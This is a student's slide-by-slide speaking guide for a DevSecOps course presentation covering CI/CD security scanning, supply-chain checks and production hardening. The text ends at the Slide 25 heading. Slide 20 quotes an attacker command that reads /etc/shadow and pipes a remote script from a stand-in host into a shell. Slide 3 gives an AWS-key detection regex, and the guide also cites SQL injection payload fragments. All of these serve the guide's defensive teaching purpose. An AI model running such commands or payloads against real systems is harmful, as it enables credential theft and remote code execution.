# Detailed Slide-by-Slide Explanation Guide — Chapters 6 & 7 Group Presentation (36 Slides)

**Presentation File:** `Ch6_Ch7_DevSecOps_Group_Presentation.pptx` (36 slides, V3 + real images)  
**Group Repository:** `https://github.com/nebyu11/ssd-group-ch6-ch7-DBU-00951-17`  
**Course:** Secure Software Development — Instructor: **Habtamu Zewdu (MSc)**  
**Course Outcomes Covered:**
- **Chapter 6:** `PO3` (Secure platforms and applications), `PTO2` (Integrate secure software development principles)
- **Chapter 7:** `PO4` (Secure network design & configure security devices), `PO5` / `PTO3` (Manage incident response and recovery)

---

## Speaker Split Overview
| Member | Slides | Estimated Time | Core Theme |
| --- | :---: | :---: | --- |
| **Member 1 — Nebyu Essayas (`DBU/00951/17`)** | Slides **1–6** | ~3.5 min | Cover, Roadmap, Shift-Left Secret Scanning (Gitleaks), Semgrep SAST, ESLint/Bandit Linting & Real Proof |
| **Member 2** | Slides **7–16** | ~4.5 min | Supply Chain (SCA/SBOM/Containers), DAST vs. IAST, Risk Formula, Policy-as-Code Gates & Ch. 6 Fintech Capstone |
| **Member 3** | Slides **17–25** | ~4.0 min | Ch. 7 Ops Threat Landscape, Hardening, K8s/Kyverno/Falco eBPF, Vault/OIDC, IAM Diff & Canary Rollouts |
| **Member 4** | Slides **26–36** | ~4.0 min | SIEM/Logging/Backups, 6-Stage IR Lifecycle, CloudTrail Tabletop, Live Validator Proof, Ch. 7 Checklist, Architecture & Synthesis |

---

# PART 1 — MEMBER 1 (Slides 1–6)

## Slide 1 — End-to-End DevSecOps: Automated Pipeline Security (Ch. 6) & Production Ops Hardening (Ch. 7)
- **Maps to Instructor Deck:** Slides 1 & 26 (Chapter 6 & Chapter 7 title slides).
- **What It Explains:** Introduces the group, instructor, course outcomes, and the central fact that this deck covers **both** security inside the build pipeline (Chapter 6: stopping defects *before* deployment) and security in production operations (Chapter 7: hardening cloud infrastructure *after* deployment). The member table maps each student to a specific technical domain and real proof file.
- **How to Present It:**
  > *"Good morning/afternoon, Mr. Habtamu and classmates. Our group is presenting Chapters 6 and 7 together as one complete end-to-end DevSecOps story: how we stop vulnerable code automatically inside the CI/CD pipeline, and how we harden and monitor the system once it reaches production. Every claim in this deck is backed by real GitHub Actions runs and real local PowerShell executions in our standalone group repository."*
- **Likely Q&A:** *Why combine Chapters 6 and 7 into one presentation?* → Because Ch. 6 covers pre-deployment pipeline defense (`Dev → Build → Stage`) and Ch. 7 covers post-deployment runtime defense (`Prod`). Without both, you either ship insecure code or deploy clean code onto an insecure cloud.

---

## Slide 2 — Presentation Roadmap & Threat Surface Overview (Dev → Build → Stage → Prod)
- **Maps to Instructor Deck:** Slides 2–4 & 27 (Objectives, CI/CD Overview, Shift-Left).
- **What It Explains:**
  - Introduces the core **Toolbox vs. Toolchain** test: *"When a vulnerability is found, does something happen automatically?"* If nobody is blocked and a PDF just sits in an inbox, you have a **Toolbox**. If a failing check automatically blocks a PR merge or triggers an alert/rollback, you have a **Toolchain**.
  - Breaks the SDLC into 4 stages:
    1. **DEV:** Gitleaks, Semgrep, ESLint/Bandit (fastest feedback, seconds)
    2. **BUILD:** Trivy FS, Syft CycloneDX SBOM, Hard/Soft Policy Gates
    3. **STAGE:** OWASP ZAP DAST (baseline, authenticated full, OpenAPI) + IAST
    4. **PROD (Ch. 7):** IAM, Vault/OIDC, VPC, WAF, Falco eBPF, SIEM & 6-month IR tabletop
- **How to Present It:**
  > *"Our thesis is simple: security tools only scale when they are wired into automated feedback loops. Across these four stages, each control catches a different class of risk—secrets and code bugs in Dev, vulnerable libraries in Build, runtime behavior in Stage, and cloud misconfigurations or live breaches in Production."*
- **Likely Q&A:** *Why is Shift-Left cheaper?* → Fixing a SQL injection or leaked key inside an open PR takes minutes by the developer who wrote it; fixing it in production costs incident response, forensics, downtime, rotation, and reputational loss.

---

## Slide 3 — Shift-Left Secret Scanning: Gitleaks & the Golden Rule of Secrets
- **Maps to Instructor Deck:** Slides 5, 8–9 (Secret Scanning with Gitleaks, Option A Pre-Commit & Option B GitHub Actions).
- **What It Explains:**
  - **Dual detection engine:** Gitleaks combines provider-specific **regex patterns** (like `AKIA[0-9A-Z]{16}` under `RuleID: aws-access-token`) with **Shannon entropy** checks to catch random high-entropy tokens/keys that don't match known prefixes.
  - **Local pre-commit hook (`.pre-commit-config.yaml`):** Stops staged secrets before they even enter the local Git repository.
  - **Why `fetch-depth: 0` is mandatory in CI:** By default, `actions/checkout@v4` creates a **shallow clone (`fetch-depth: 1`)** containing only the latest commit snapshot (`HEAD`). If Commit 2 leaked `database.env` and Commit 3 deleted it, a shallow clone misses Commit 2 completely. `fetch-depth: 0` pulls the full commit DAG so Gitleaks scans every commit in the PR.
  - **The Golden Rule of Secrets:** Deleting a secret file with `git rm database.env` in a *new* commit leaves the secret blob permanently inside the parent commit (`C2`). You must rewrite history (`git rm` → `git add safe_file` → `git commit --amend` → `git push --force`, or `git-filter-repo` for multi-commit leaks) **and** immediately revoke/rotate the key if it ever touched a remote server.
- **How to Present It:**
  > *"Gitleaks uses both regex rules and entropy scoring to stop credentials before they ever reach `main`. Two rules matter most here: first, always set `fetch-depth: 0` in GitHub Actions so Gitleaks scans the full commit history instead of only `HEAD`. Second, never just run `git rm` on a leaked `.env` file in a new commit—because Git's DAG keeps the old commit blob forever. You have to amend or filter history and rotate the exposed key."*
- **Likely Q&A:** *If a leaked key is removed using `git commit --amend` and force-pushed, is it completely safe?* → Only if it never reached a remote or wasn't cloned/scraped by anyone else. Once a key touches a public repo or remote CI server, treat it as compromised and rotate/revoke it immediately.

---

## Slide 4 — Lightweight Diff-Aware SAST: Semgrep AST & Taint Tracking
- **Maps to Instructor Deck:** Slides 5, 10–11, 19–20 (Step 2 Semgrep SAST, SAST Pros/Cons).
- **What It Explains:**
  - **3 SAST analysis tiers:** (1) Fast **AST/pattern matching** (syntax-aware, avoids regex fragility), (2) **Semantic type analysis**, and (3) Deep **taint tracking** tracing untrusted `source` (`req.query.id`) → `sink` (`db.all()`).
  - **Why string concatenation causes SQL Injection (CWE-89):** `"SELECT * FROM users WHERE id = " + userId` merges the **SQL control plane** (grammar/keywords) with the **data plane** (user input), allowing tautology (`1 OR 1=1`), `UNION SELECT`, or stacked queries. Parameterized queries (`?` placeholder + `[role]`) keep user input strictly as literal data.
  - **Why `--error` is required locally:** Without `--error`, `semgrep scan` prints findings to stdout but exits `0`, letting `pre-commit` allow the vulnerable commit through.
  - **Diff-aware PR scanning:** Full-repo scans on legacy codebases take too long and overwhelm developers with old debt. Running Semgrep on `pull_request` scans *only the changed lines*—so a newly added vulnerable `/admin` route fails immediately while legacy `/user` doesn't block unrelated PRs.
- **How to Present It:**
  > *"Semgrep parses code into an Abstract Syntax Tree rather than doing fragile text grep. That lets it catch SQL injection reliably where untrusted input concatenates into a query string. On pull requests, we run it diff-aware so it blocks newly introduced vulnerabilities without drowning developers in old baseline warnings—and locally we pass `--error` so pre-commit actually gets a non-zero exit code."*
- **Likely Q&A:** *What is SAST's biggest weakness?* → It never executes the app, so it misses runtime/configuration issues (missing CSP headers, misconfigured auth middleware, live SSRF) and can produce false positives. That is why we pair it with DAST/IAST later.

---

## Slide 5 — Secure Coding Linting (ESLint & Bandit) & Defeating `--no-verify`
- **Maps to Instructor Deck:** Slides 5, 12–13 (Step 3 Linting ESLint/Bandit, Blocking the PR).
- **What It Explains:**
  - **JavaScript/Node:** `eslint` + `eslint-plugin-security` configured in `.eslintrc.json` with `"no-eval": "error"` and `"security/detect-object-injection": "warn"`.
  - **Why `eval()` is catastrophic (RCE / CWE-94):** `eval(req.query.math)` compiles and executes arbitrary attacker-supplied JavaScript inside the Node.js V8 runtime—enabling `require('fs')`, `child_process`, environment-variable theft, and full server takeover. Fix: use a safe expression parser like `mathjs`.
  - **Python equivalent:** `bandit -r . -ll` flags dangerous patterns like `eval()`, `pickle`, `subprocess(..., shell=True)`, weak hashes (`MD5`/`SHA1`), and hardcoded passwords.
  - **`--max-warnings=0`:** Promotes security warnings into build-breaking errors so issues cannot quietly accumulate.
  - **Defeating `git commit --no-verify`:** Local pre-commit hooks run on the developer's laptop and can be bypassed in one flag (`--no-verify`). Therefore, **server-side CI checks + GitHub Branch Protection** on `main` are mandatory—they run on GitHub's runner and cannot be skipped.
- **How to Present It:**
  > *"Security linters enforce safe coding habits directly in the editor and PR. In Node.js, ESLint's `no-eval` rule blocks Remote Code Execution; in Python, Bandit plays the exact same role. The key governance lesson is that local hooks are just fast convenience—any developer can bypass them with `git commit --no-verify`. That is why we re-run the exact same check server-side in GitHub Actions and lock `main` with branch protection."*
- **Likely Q&A:** *Why keep pre-commit hooks if CI already enforces them?* → Speed and UX. Catching a bug in 2 seconds before pushing saves CI minutes and keeps developers from polluting PR history with secret-leak commits.

---

## Slide 6 — Real Executed Proof: Gitleaks, Semgrep & ESLint Blocking (Live GitHub)
- **Maps to Instructor Deck:** Slide 13 (Visual proof of blocked commits/PRs).
- **What It Explains:** Shows three **genuine `github.com` screenshots** (no fake terminal frames!) from `nebyu11/ssd-lab-portfolio-DBU-00951-17/tree/main/evidence`:
  - **`L2-1`:** Real Gitleaks pre-commit hook blocking `config.py:5` (`RuleID: aws-access-token`, `exit code: 1`, Run `#50677735953`).
  - **`L3-1`:** Real Semgrep pre-commit hook blocking `app.js` SQLi (`sqlite-sqli-string-concat`, `exit code: 1`, Run `#50678868805`).
  - **`L4-1`:** Real GitHub Actions PR `#7` ESLint failure (`no-eval`, `✖ 2 problems (1 error, 1 warning)`, `exit code 1`, Run `#50677971817`).
- **How to Present It:**
  > *"Rather than showing mockups, Slide 6 shows three live evidence pages directly on GitHub: Gitleaks catching our planted AWS key on line 5, Semgrep blocking SQL string concatenation with exit code 1, and ESLint failing PR #7 on `eval()`. Every link is clickable and publicly verifiable."*
- **Likely Q&A:** *Why publish these under `evidence/` in the repo?* → Because GitHub hides raw Actions step logs from signed-out visitors (`"Sign in to view logs"`). Storing the unmodified artifacts under `evidence/` lets the instructor inspect both the run link and the exact output with zero login required.

---

# PART 2 — MEMBER 2 (Slides 7–16)

## Slide 7 — Modern Supply Chain Security: SCA, CycloneDX SBOM & Container Layers
- **Maps to Instructor Deck:** Slide 14 (Build & Dependency Stage: SCA, SBOM Generation, Container Scanning).
- **What It Explains:**
  - **Supply chain reality:** 80–90% of a modern app comes from direct dependencies, transitive dependencies, and base OS packages inside Docker images.
  - **SCA (Trivy FS):** Scans lockfiles (`package-lock.json`) and flags known CVEs—for example, `lodash@4.17.15` triggers **`CVE-2020-8203`** (Prototype Pollution, fixed in `4.17.19+`).
  - **SBOM (Syft → CycloneDX JSON):** Produces a machine-readable Software Bill of Materials listing every package, version, PURL, and CPE. Required by **US Executive Order 14028** and the **EU Cyber Resilience Act (CRA)**; also enables *"Build Once, Query Many"* when a new zero-day hits without rebuilding images.
  - **Container layer scanning:** `trivy image` checks *both* OS-layer packages (Debian/Alpine `glibc`, `openssl`, `tar`) and language-layer packages (`npm`, `pip`).
  - **`ignore-unfixed: true`:** Avoids breaking builds when upstream maintainers have not released a patch yet—paired with Soft Gate SARIF visibility and compensating controls (WAF, network isolation).
- **How to Present It:**
  > *"Most code in production wasn't written by our team—it comes from open-source packages and container base images. We use Trivy FS to catch vulnerable dependencies like `lodash@4.17.15`, Syft to emit a CycloneDX SBOM for compliance and fast zero-day lookup, and Trivy image scanning to inspect both the OS layer and the npm layer inside Docker."*
- **Likely Q&A:** *What is the danger of `ignore-unfixed: true`?* → An unpatched critical vulnerability won't fail the Hard Gate. That is why we never drop it silently—we still log it via a Soft Gate SARIF report, apply compensating controls, and re-scan nightly.

---

## Slide 8 — Dynamic & Interactive Testing: OWASP ZAP (DAST) vs. IAST
- **Maps to Instructor Deck:** Slides 15, 21–23 (Staging & Dynamic Testing, DAST Pros/Cons, SAST vs. DAST).
- **What It Explains:**
  - **3 OWASP ZAP modes:**
    1. **Passive Baseline (`zap-baseline.py`):** Safe spidering; checks headers, CSP, cookies, and JS leaks with no attack payloads.
    2. **Authenticated Full Active (`zap-full-scan.py`):** Obtains a JWT and injects `Authorization: Bearer <TOKEN>` via ZAP's replacer config to actively test authenticated endpoints for SQLi/XSS (*staging only!*).
    3. **OpenAPI Spec-Driven (`zap-api-scan.py`):** Consumes `openapi.json` to test REST APIs (BOLA, Mass Assignment, rate limiting, input validation).
  - **`if: always()` artifact pattern:** Ensures `report_html.html` is always uploaded so QA/Dev can inspect findings even when ZAP fails the build. (Upgraded `@v0.12.0` → `@v0.15.0` on live GitHub Actions due to GitHub retiring v3 artifact uploads.)
  - **DAST vs. IAST:** DAST is black-box external HTTP (15–50% false positive rate, crawl-limited, any language, no exact line number). IAST instruments an agent *inside* the runtime (JVM/.NET/Node) to observe real execution (<5% false positives, exact file + line number, limited by automated test coverage).
- **How to Present It:**
  > *"DAST tests the running app from the outside like an attacker. We use ZAP in three modes—baseline for quick PR feedback, authenticated full active scan with JWT injection in staging, and OpenAPI scan for REST endpoints. Its main limitation is higher false positives and no source line number, which is where IAST helps by instrumenting the app runtime for exact file-and-line precision."*
- **Likely Q&A:** *Why should you never run `zap-full-scan.py` against production?* → Active scanning fires real SQLi, XSS, and fuzzing payloads that can mutate/corrupt database records, trigger mass emails/orders, or cause denial of service.

---

## Slide 9 — Real Executed Proof: Trivy FS, Syft SBOM & Live OWASP ZAP Report
- **Maps to Instructor Deck:** Slides 14–15 (SCA, SBOM & DAST output proof).
- **What It Explains:** Three genuine live captures:
  - **`L5-1`:** Real `aquasec/trivy` FS scan on GitHub finding **4 HIGH CVEs** in `package-lock.json` (`lodash@4.17.15` / `CVE-2020-8203`).
  - **`L5-2`:** Real `anchore/syft` CycloneDX `1.7` SBOM excerpt pinpointing `pkg:npm/lodash@4.17.15` (71 components total).
  - **`L6-1`:** Real **OWASP ZAP 2.17.1** HTML report generated against live **OWASP Juice Shop** (Medium: 2, Low: 3, Info: 3).
- **How to Present It:**
  > *"Here is the live output of our build and staging stages: Trivy flags four real high-severity CVEs in `lodash@4.17.15`, Syft captures that exact package inside a CycloneDX 1.7 SBOM, and OWASP ZAP generates a real HTML alert report against OWASP Juice Shop."*
- **Likely Q&A:** *Why does CycloneDX matter during a zero-day like Log4Shell?* → Instead of rebuilding and re-scanning every repo, security searches archived SBOMs in seconds to list every affected service and version.

---

## Slide 10 — Risk-Based Vulnerability Prioritization & P0–P4 SLA Matrix
- **Maps to Instructor Deck:** Slide 18 (False Positives & Vulnerability Triage, MTTR).
- **What It Explains:**
  - **Why CVSS alone fails:** CVSS measures *theoretical* severity, not whether anyone is exploiting the bug or whether the vulnerable code is reachable.
  - **Modern prioritization formula:** `Real Priority = CVSS (Severity) × EPSS (Exploit Likelihood) × CISA KEV (Confirmed Exploited)` plus context multipliers (reachability, internet exposure, data sensitivity, compensating controls).
  - **P0–P4 SLA table:** Maps real risk directly to response urgency — **P0** (KEV + reachable + internet-facing → fix NOW), **P1** (7 days), **P2** (30 days), **P3** (sprint backlog), **P4** (track/batch).
- **How to Present It:**
  > *"Not every CVSS 9.8 deserves to stop a production hotfix. Combining CVSS with EPSS exploitation probability, CISA's Known Exploited Vulnerabilities catalog, and reachability lets teams focus Hard Gates and P0 SLAs on bugs attackers actually use."*
- **Likely Q&A:** *What metric tracks triage efficiency?* → **MTTR (Mean Time to Remediate)** and **False Positive Rate**, directly noted on the instructor's Slide 18.

---

## Slide 11 — Policy-as-Code & Security Gates: Two-Job Hard + Soft Pattern
- **Maps to Instructor Deck:** Slide 17 (Configuring Security Gates & Thresholds: Hard vs. Soft Gates).
- **What It Explains:**
  - **Why a single threshold fails:** Too strict → constant red PRs, alert fatigue, and engineers begging for overrides. Too loose → critical bugs sneak into `main`.
  - **Two-job solution:**
    - **Hard Gate (`exit-code: '1'`):** Fails the build and blocks merge for fixable `CRITICAL`/`HIGH` CVEs (`ignore-unfixed: true`).
    - **Soft Gate (`exit-code: '0'` + SARIF):** Never blocks merge for `MEDIUM`/`LOW` or unfixed items; exports `trivy-soft.sarif` → `github/codeql-action/upload-sarif@v3` → searchable alerts in GitHub's **Security tab**.
  - **Policy-as-Code hygiene:** `security-policy.yaml` lives in Git under PR review, requires **mandatory sunset expiration dates** on every waiver (`ignore:`), and pins GitHub Action tags (`@v0.36.0`) instead of mutable `@master`.
- **How to Present It:**
  > *"Running two jobs instead of one eliminates alert fatigue while keeping complete visibility. The Hard Gate enforces non-negotiable security by failing fixable critical and high CVEs, while the Soft Gate always passes and uploads SARIF telemetry to GitHub's Security tab so nothing gets lost."*
- **Likely Q&A:** *Why require expiration dates on `ignore:` rules?* → Permanent exceptions quietly become invisible permanent vulnerabilities. Sunset dates force periodic re-evaluation when upstream patches land.

---

## Slide 12 — Context-Aware Path Overrides & Cross-Platform Gate Enforcement
- **Maps to Instructor Deck:** Slides 17–18 (Tuning thresholds across platforms).
- **What It Explains:**
  - **Risk proportionality:** Editing `auth/**`, `payment/**`, or `**/secrets*` carries vastly higher blast radius than editing `README.md`, so `max_criticality` applies tighter `CRITICAL_ONLY` thresholds on high-risk directories.
  - **Cross-platform parity:** The exact same gate concept works everywhere:
    - **GitHub:** `actions/dependency-review-action@v4` (`fail-on-severity: 'high'`, `deny-licenses: 'GPL-3.0,AGPL-3.0'`)
    - **GitLab:** MR Approval Policy requiring `security_team` sign-off on critical findings
    - **Jenkins:** Scripted Groovy reading `fortify-results.json` and calling `error()` when `highRiskCount > 0`
- **How to Present It:**
  > *"Policy-as-Code isn't tied to GitHub. Whether a company runs GitHub Actions, GitLab, or Jenkins, the principle stays identical: enforce stricter thresholds on critical paths like `auth/` and `payment/`, and block banned copyleft licenses like GPL/AGPL automatically."*
- **Likely Q&A:** *Why block GPL-3.0 or AGPL-3.0 in a commercial app?* → Strong copyleft licenses can legally require releasing proprietary source code if linked/distributed improperly—so SCA covers both CVE *and* license compliance.

---

## Slide 13 — Ch. 6 Capstone: Fintech CI/CD Pipeline Transformation ('Before' & Tool Map)
- **Maps to Instructor Deck:** Chapter 6 Capstone Activity PDF (Fintech Scenario & Task 1 Tool Placement).
- **What It Explains:**
  - **Scenario:** A Fintech pipeline only ran `npm ci`, `npm test`, and `docker build`. Security happened manually at sprint end—causing slow releases and late rework.
  - **Task 1 Tool Map:** Places each tool at its highest-leverage stage:
    - **Gitleaks** → Pre-Commit / PR (stop secrets entering Git history)
    - **Semgrep** → PR / Pre-build (catch code flaws before compilation)
    - **Trivy FS** → PR / Build (block vulnerable libs before packaging)
    - **OWASP ZAP** → Staging / Post-build (probe the running HTTP app)
- **How to Present It:**
  > *"In the Chapter 6 Capstone, we transformed a real Fintech pipeline that previously had zero automated security. Step one was placing every tool at the exact stage where it runs fastest and gives the most accurate signal—from Gitleaks on the commit all the way to ZAP in staging."*
- **Likely Q&A:** *Why not run OWASP ZAP before `npm test`?* → ZAP needs a built and running HTTP server; it cannot scan static source files.

---

## Slide 14 — Ch. 6 Capstone: 'After' Pipeline — Semgrep SAST + Trivy Hard Gate
- **Maps to Instructor Deck:** Chapter 6 Capstone Task 2 (Hard Gate inside `build-and-test`).
- **What It Explains:** Upgrades `build-and-test` so **Semgrep SAST** (`p/security-audit p/secrets`) and **Trivy SCA Hard Gate** (`aquasecurity/trivy-action@v0.36.0`, `scan-type: 'fs'`, `severity: 'CRITICAL'`, `exit-code: '1'`) run **before** Node setup and Docker build—failing fast in seconds and saving runner time on broken builds.
- **How to Present It:**
  > *"Notice two deliberate engineering decisions here: first, SAST and SCA run *before* the Docker build so critical defects fail fast in seconds. Second, we pinned Trivy to the exact live release tag `@v0.36.0` (with the leading `v`) because GitHub Actions rejects `@0.36.0` without it."*
- **Likely Q&A:** *What happens if Trivy finds a `MEDIUM` CVE in this Fintech capstone?* → With `severity: 'CRITICAL'`, it passes the Hard Gate (though in our full portfolio we pair it with a Soft Gate SARIF job so MEDIUMs stay visible).

---

## Slide 15 — Ch. 6 Capstone: End-to-End CI/CD Pipeline & Dependent `dast-scan` Job
- **Maps to Instructor Deck:** Chapter 6 Capstone Task 3 (`needs: build-and-test`) + Instructor Slide 24 (Pipeline Diagram).
- **What It Explains:**
  - Crisp end-to-end visual flow: `Pre-Commit → PR & Build CI → SCA & SBOM → Hard/Soft Gate → Staging DAST`.
  - Explains **`needs: build-and-test`**: forces GitHub Actions to run `dast-scan` **only after** static checks, unit tests, and the container build succeed.
  - Uses `zaproxy/action-baseline@v0.15.0` with `fail_action: true` (or `false` when inspecting baseline alerts) and `if: always()` report upload.
- **How to Present It:**
  > *"This diagram sums up all of Chapter 6 on one slide. Every stage feeds the next, and `needs: build-and-test` guarantees our dynamic OWASP ZAP scan never wastes time probing a build that already failed static or supply-chain security."*
- **Likely Q&A:** *Why is `dast-scan` a separate job instead of another step inside `build-and-test`?* → Separation of concerns, isolated runner/environment lifecycle, clear status checks, and the ability to target a live staging URL after deployment artifacts exist.

---

## Slide 16 — Real Live Execution Proof: Ch. 6 Pipeline Before vs. After (`DBU/00951/17`)
- **Maps to Instructor Deck:** Slide 13 (Red X vs. Green Check PR proof).
- **What It Explains:** Real GitHub PR screenshots from `nebyu11/secure-pipeline-assignment-DBU-00951-17`:
  - **PR `#5` (Red X):** All 3 Part 2 gates (Semgrep SAST, Trivy `lodash@4.17.15`, Checkov IaC) failed simultaneously.
  - **PR `#7` (9× Green ✓):** Full pipeline passed including Hard/Soft Gates, SARIF upload, and `dast-scan`.
  - Highlights **two genuine real-world discoveries:** (1) Hard Gate caught actual `CVE-2026-73566` inside `node:20-slim`'s bundled `node-tar` → fixed via multi-stage `node:22-alpine` stripping `npm`/`tar`; (2) bumped `zaproxy/action-baseline` `v0.12.0` → `v0.15.0` to fix GitHub's retired v3 artifact upload endpoint.
- **How to Present It:**
  > *"Slide 16 proves the pipeline catches real bugs—not just planted ones. On PR #5, Semgrep, Trivy, and Checkov all blocked the merge. Even better, during PR #7 our Hard Gate unexpectedly caught real `CVE-2026-73566` inside `node:20-slim`'s bundled `tar`, forcing us to build a hardened multi-stage Alpine image that removes `npm` and `tar` from production."*
- **Likely Q&A:** *Why remove `npm` and `npx` from the final production image?* → Production only needs `node app.js` and `node_modules`. Removing package managers shrinks the image attack surface and eliminates build-time CVEs entirely.

---

# PART 3 — MEMBER 3 (Slides 17–25)

## Slide 17 — Chapter 7: The 'Ops' Threat Landscape (Deployment Is Not the End)
- **Maps to Instructor Deck:** Slides 26–28 (Chapter 7 Intro, Objectives `PO4/PO5/PTO3`, Ops Threat Landscape).
- **What It Explains:** Ranks the **top 5 production operational threats**:
  1. **#1 Misconfigurations** (public S3 buckets, open SSH `0.0.0.0/0:22`)
  2. **#2 Exposed Secrets** (env vars, container layers, config files)
  3. **#3 Over-Privileged Identities** (wildcard `Action: '*'`, `Resource: '*'`)
  4. **#4 Vulnerable Running Images** (unpatched EOL containers drifting in prod)
  5. **#5 Lack of Visibility** (no centralized alerts, wiped host logs)
- **How to Present It:**
  > *"Even code that passes every single Chapter 6 gate can get breached in five minutes if deployed onto a misconfigured cloud. Chapter 7 shifts focus to the Ops side—starting with the number one cause of cloud breaches: simple misconfigurations like public storage buckets and open admin ports."*
- **Likely Q&A:** *Why is #1 misconfiguration harder to catch with SAST?* → Because SAST inspects app code (`app.js`), not cloud settings (`terraform/main.tf`, S3 ACLs, IAM policies). That requires IaC scanning (Checkov/tfsec) and runtime posture checks.

---

## Slide 18 — Infrastructure Hardening, K8s Admission Control & eBPF Runtime Defense
- **Maps to Instructor Deck:** Slides 26 & 29 (Docker/Kubernetes Basics, Infrastructure & Environment Hardening).
- **What It Explains:**
  - **Least-privilege IAM** (zero `*` wildcards), **VPC network segmentation** (public / private-app / private-DB subnets), and **IaC repeatability** (Terraform + Ansible scanned with Checkov).
  - **Critical distinction:**
    - **Admission Control (OPA/Gatekeeper, Kyverno):** *Preventive* gate **before** a pod starts (blocks root containers, unsigned images, missing resource limits).
    - **eBPF Runtime Detection (Falco, Tetragon):** *Detective* sensor **while** a container is running (watches Linux kernel syscalls like `execve()` for reverse shells or `/etc/shadow` reads).
- **How to Present It:**
  > *"Hardening creates defense in depth across three moments: Build time with minimal images, Deploy time with Admission Control like Kyverno acting as a bouncer before pods launch, and Runtime with eBPF sensors like Falco watching live kernel syscalls."*
- **Likely Q&A:** *If Kyverno blocks bad pods, why do you still need Falco?* → Because a zero-day RCE inside an *approved, compliant* pod still allows an attacker to spawn `/bin/sh` at runtime. Kyverno cannot see post-launch behavior; Falco can.

---

## Slide 19 — Worked Example 7.1: Real Kyverno Admission Policy & Falco eBPF Rule
- **Maps to Instructor Deck:** Slide 26 (Kubernetes Security — practical worked example).
- **What It Explains:** Real production YAML contrasting `validationFailureAction: Enforce` in Kyverno (`runAsNonRoot: true`) against a Falco eBPF rule triggering `priority: CRITICAL` whenever a shell (`sh`, `bash`) spawns inside a running container.
- **How to Present It:**
  > *"Here are the exact YAML policies side by side. The top Kyverno `ClusterPolicy` rejects any pod manifest that tries to run as root. The bottom Falco rule hooks Linux syscalls via eBPF and immediately alerts the SOC if a shell ever spawns inside a running production container."*
- **Likely Q&A:** *What performance overhead does Falco eBPF add?* → Typically sub-millisecond (<1% CPU) because filtering happens safely inside the Linux kernel via eBPF instead of heavy userspace proxies.

---

## Slide 20 — Real-Life Example 7.2: Kyverno Admission Gate vs. Falco eBPF Alert
- **Maps to Instructor Deck:** Visual companion to Slide 19.
- **What It Explains:** Side-by-side vector flow showing:
  - Left (Preventive): `kubectl apply` root pod → **`HTTP 403 REJECTED`** vs. hardened non-root pod → **`ALLOWED`**.
  - Right (Detective): Attacker runs `/bin/sh -c "cat /etc/shadow && curl evil.sh | sh"` → eBPF catches `execve()`/`openat()` → **`FALCO ALERT [CRITICAL] → SIEM/PagerDuty (<1 sec)`**.
- **How to Present It:**
  > *"Visually, you can see why both layers matter: Kyverno slams the door before a risky container starts, while Falco catches an attacker who slips through a zero-day inside an already-running container."*
- **Likely Q&A:** *What should happen right after that Falco alert fires?* → Automated containment: isolate the pod via NetworkPolicy, capture volatile forensics, revoke its service-account token, and redeploy from a clean signed image.

---

## Slide 21 — Secrets & Identity Architecture: Vault, Rotation & OIDC Federation
- **Maps to Instructor Deck:** Slide 30 (Secrets & Identity Management).
- **What It Explains:**
  - Dedicated Secrets Managers (**HashiCorp Vault**, **AWS Secrets Manager**) replace `.env` files and plaintext CI variables.
  - **90-day (or shorter) auto-rotation** shrinks the window of exposure if a credential ever leaks.
  - **OIDC Workload Identity Federation:** Eliminates static `AWS_ACCESS_KEY_ID` / secret keys stored in GitHub Secrets. Using `permissions: id-token: write`, GitHub mints a short-lived signed JWT that AWS STS exchanges for a **15–60 minute temporary role credential** scoped strictly to that repo and branch.
- **How to Present It:**
  > *"Static cloud keys stored inside GitHub Secrets never expire until someone manually rotates them—and many teams forget. With OIDC Workload Identity Federation, GitHub proves its identity using a short-lived signed JWT and receives a temporary 15-to-60-minute token. There is zero standing credential left to steal."*
- **Likely Q&A:** *How does AWS know a malicious fork can't assume the CI deploy role?* → The IAM trust policy strictly checks the OIDC JWT `sub` claim (matching exact org, repo, and branch, e.g., `repo:nebyu11/...:ref:refs/heads/main`).

---

## Slide 22 — Real-Life Example 7.1: AWS IAM Wildcard Breach vs. Scoped Least Privilege
- **Maps to Instructor Deck:** Slide 29 (Principle of Least Privilege — practical worked example).
- **What It Explains:** Side-by-side IAM JSON showing why `Action: "*"`, `Resource: "*"` gives a compromised npm package **100% AWS account takeover** (delete RDS, disable CloudTrail, create backdoor admins), whereas scoping strictly to `["s3:GetObject", "s3:ListBucket"]` on a single bucket with `aws:SecureTransport: "true"` cuts blast radius to read-only access on one bucket.
- **How to Present It:**
  > *"On the left is a classic misconfiguration: wildcard IAM. If one dependency gets compromised, the attacker owns the entire AWS account. On the right, least privilege limits that exact same compromised app to read-only HTTPS access on a single S3 bucket."*
- **Likely Q&A:** *What does `aws:SecureTransport: "true"` enforce?* → It denies plain unencrypted HTTP requests and forces TLS/HTTPS for every S3 operation.

---

## Slide 23 — Zero-Downtime Safe Deployment Strategies Comparison
- **Maps to Instructor Deck:** Slide 31 (Safe Deployment Strategies).
- **What It Explains:** Technical comparison table of **Blue/Green** (2× infra, 100% atomic flip, instant `<5s` rollback, full blast radius if buggy), **Canary Release** (`1%→5%→25%→100%`, minimal blast radius, 1.1× cost, progressive verification), **Feature Flags** (cohort-scoped, sub-second toggle), and **Automated Health-Check Rollbacks** (SLO/error-rate triggers automatic revert in `<1 min`).
- **How to Present It:**
  > *"Safe deployments protect availability and security simultaneously. Blue/Green gives instant rollback at double the compute cost; Canary keeps blast radius tiny by shifting only a small slice of users first. Combining Feature Flags, Canary rollouts, and automated health rollbacks gives the safest possible release path."*
- **Likely Q&A:** *Which strategy is best for a high-risk payment API update?* → Canary (starting at 1–5%) backed by automated HTTP 5xx / Falco rollback, because a bug only affects a tiny fraction of transactions before halting.

---

## Slide 24 — Worked Example 7.2: Real Canary Rollout + Automated Health Rollback
- **Maps to Instructor Deck:** Slide 31 (Canary & Automated Rollback — practical YAML example).
- **What It Explains:** Real **Argo Rollouts** YAML manifest (`checkout-api v2.4.0`) progressively shifting `5% → 5m pause → 25% → 5m pause → 50%`, gated by an analysis template checking `http-5xx-lt-1pct`. Any breach aborts and automatically drains traffic back to `v2.3.9`.
- **How to Present It:**
  > *"Instead of hoping someone watches a dashboard after deploy, this Argo Rollouts manifest enforces automated safety: it promotes from 5% to 25% to 50% only while HTTP 5xx stays below 1%. If errors spike, Argo rolls back automatically without waiting for a human."*
- **Likely Q&A:** *Can security signals trigger rollbacks too?* → Yes—you can add a Prometheus/SIEM metric checking `falco-critical-alerts == 0` right alongside HTTP 5xx rate inside the analysis template.

---

## Slide 25 — Real-Life Example 7.3: Argo Rollouts Canary Ramp & 10-Sec Auto-Rollback
